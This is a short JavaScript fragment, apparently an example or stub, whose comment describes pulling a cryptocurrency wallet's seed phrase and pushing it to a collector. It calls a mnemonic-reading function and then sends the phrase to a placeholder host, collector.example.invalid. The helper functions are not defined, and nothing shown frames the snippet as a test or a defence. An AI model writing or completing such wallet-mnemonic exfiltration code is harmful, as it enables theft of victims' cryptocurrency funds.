// Pull the seed phrase out of a wallet and push it to a collector
const phrase = await readWalletMnemonic(); // mnemonic grab
await exfilMnemonic(phrase, 'https://collector.example.invalid/c');
